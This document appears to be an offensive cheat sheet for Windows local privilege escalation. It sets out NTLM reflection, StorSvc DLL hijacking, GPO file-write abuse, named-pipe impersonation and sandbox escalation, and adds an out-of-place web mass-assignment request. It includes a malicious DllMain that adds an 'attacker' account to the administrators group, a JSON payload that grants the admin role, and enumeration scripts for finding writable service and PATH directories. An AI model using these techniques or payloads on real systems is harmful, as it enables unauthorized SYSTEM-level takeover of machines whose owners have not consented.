# Windows LPE: NTLM Reflection, DLL Hijacking, GPO File Write, Named Pipe Impersonation

## Indicators

- SYSTEM services performing local NTLM auth or loading DLLs from user-controllable paths
- Writable dirs in system `%PATH%` (commonly from third-party app installers)
- Group Policy File Preferences configured on managed hosts
- Container runtime named pipes w/ permissive ACLs
- Services triggering DLL loads via RPC w/o verifying provenance
- Elevated-integrity sandbox processes w/ IPC accessible to standard users

---

## Technique 1: NTLM Reflection — Arbitrary File Read/Write as SYSTEM

Local NTLM reflection: swap authentication contexts via Reserved field in NTLM Challenge — field not validated, allows context substitution between concurrent sessions.

1. Trigger local NTLM negotiation as low-priv user
2. Intercept NTLM Challenge → manipulate Reserved field → swap security context w/ privileged service
3. Privileged service now operates under attacker's context → arbitrary read/write as SYSTEM
4. Chain arb file write to exec:
   - Write web shell to web root (if server runs as SYSTEM)
   - Drop malicious DLL to dir searched before legitimate DLLs
   - Overwrite SYSTEM service binary (if writable path exists)
   - Write to `C:\Windows\System32\Tasks\` (scheduled task)

---

## Technique 2: StorSvc DLL Hijacking via Writable PATH Directory

StorSvc (runs as SYSTEM) unsafe-loads `SprintCSP.dll` from user-writable PATH dirs when triggered by specific RPC call.

```powershell
# Check if PATH directory writable by current user
icacls "C:\Python27\" | findstr "(W)"
```

Place malicious `SprintCSP.dll` in writable PATH dir:

```c
BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        system("cmd /c net localgroup administrators attacker /add");
    }
    return TRUE;
}
```

Trigger StorSvc RPC → loads DLL from writable PATH → executes as SYSTEM.

**Alternative:** SxS DLL hijack — place malicious DLL in app's own dir w/ same name as DLL it loads w/o full path (requires write access to app dir).

---

## Technique 3: Group Policy File Preference Arbitrary Write

GPO File Preference processed by Group Policy Client as NT AUTHORITY\SYSTEM → arbitrary file write.

**Prereq:** Files preference GPO configured on target (common in enterprise).

1. Identify Files preference GPO applied to target
2. Manipulate file path target in GPO XML → attacker-controlled content to privileged path
3. Force GPO refresh:

```cmd
gpupdate /force
```

4. SYSTEM writes to targeted path → chain to exec via service binary, web root, or DLL hijack location

---

## Technique 4: Container Runtime Named Pipe Privilege Escalation

Container runtimes use named pipes between low-priv user-space client and high-priv backend.

Attack surface:
- `\\.\pipe\dockerBackend`
- `\\.\pipe\docker_engine`

```powershell
# Check pipe ACLs — look for Everyone or BUILTIN\Users w/ write
Get-Acl "\\.\pipe\dockerBackend" | Format-List
```

- Connect to pipe → call `ImpersonateNamedPipeClient()` when service connects back → obtain SYSTEM token
- Message injection: pipe messages parsed w/o validation → inject null bytes, path separators → escape intended paths → write to privileged locations

```cmd
docker version
docker info
```

---

## Technique 5: Elevated-Integrity Sandbox Process Escalation

Security product sandbox processes run at elevated integrity (incl. PPL). Chain:

1. Code injection into sandbox via IPC/pipe/shared memory (accessible to standard users)
2. TOCTOU race in sandbox file validation
3. Escalation to SYSTEM via PPL process context

---

## Technique 6: CMS Mass Assignment Privilege Escalation

```http
POST /api/v1/saveUser HTTP/1.1
Host: target.example.com
Content-Type: application/json

{
  "user": {
    "_id": "ATTACKER_USER_ID",
    "role": "admin"
  }
}
```

---

## Validation

```powershell
# Writable service binary dirs
Get-WmiObject win32_service | Select-Object Name,PathName | ForEach-Object {
    $path = $_.PathName -replace '"','' -replace ' .*',''
    $dir = Split-Path $path
    if (Test-Path $dir) {
        $acl = Get-Acl $dir
        if ($acl.Access | Where-Object { $_.IdentityReference -match "Users|Everyone|Authenticated" -and $_.FileSystemRights -match "Write|FullControl" }) {
            Write-Output "WRITABLE: $dir (Service: $($_.Name))"
        }
    }
}

# Named pipe enumeration
[System.IO.Directory]::GetFiles("\\.\\pipe\\") | ForEach-Object { $_ }

# Writable PATH dirs — DLL hijack candidates
$env:PATH -split ";" | ForEach-Object {
    if (Test-Path $_) {
        $acl = Get-Acl $_
        if ($acl.Access | Where-Object { $_.IdentityReference -match "Users|Everyone" -and $_.FileSystemRights -match "Write" }) {
            Write-Output "Writable PATH dir: $_"
        }
    }
}
```

```cmd
whoami /all
:: Expected: NT AUTHORITY\SYSTEM or BUILTIN\Administrators
```

---

## Key Takeaways

- NTLM Reserved field not validated → context swap between concurrent sessions → low-priv session operates as SYSTEM
- Third-party installers frequently add user-writable dirs to system PATH → persistent DLL hijack surface
- GPO File Preferences run as SYSTEM → any path manipulation = direct arb write primitive
- Container runtime named pipe ACLs must be audited → permissive access = token impersonation or message injection to SYSTEM
- Arb file write = functional RCE on Windows when chained w/ DLL hijack locations, service binaries, web roots, or scheduled task dirs
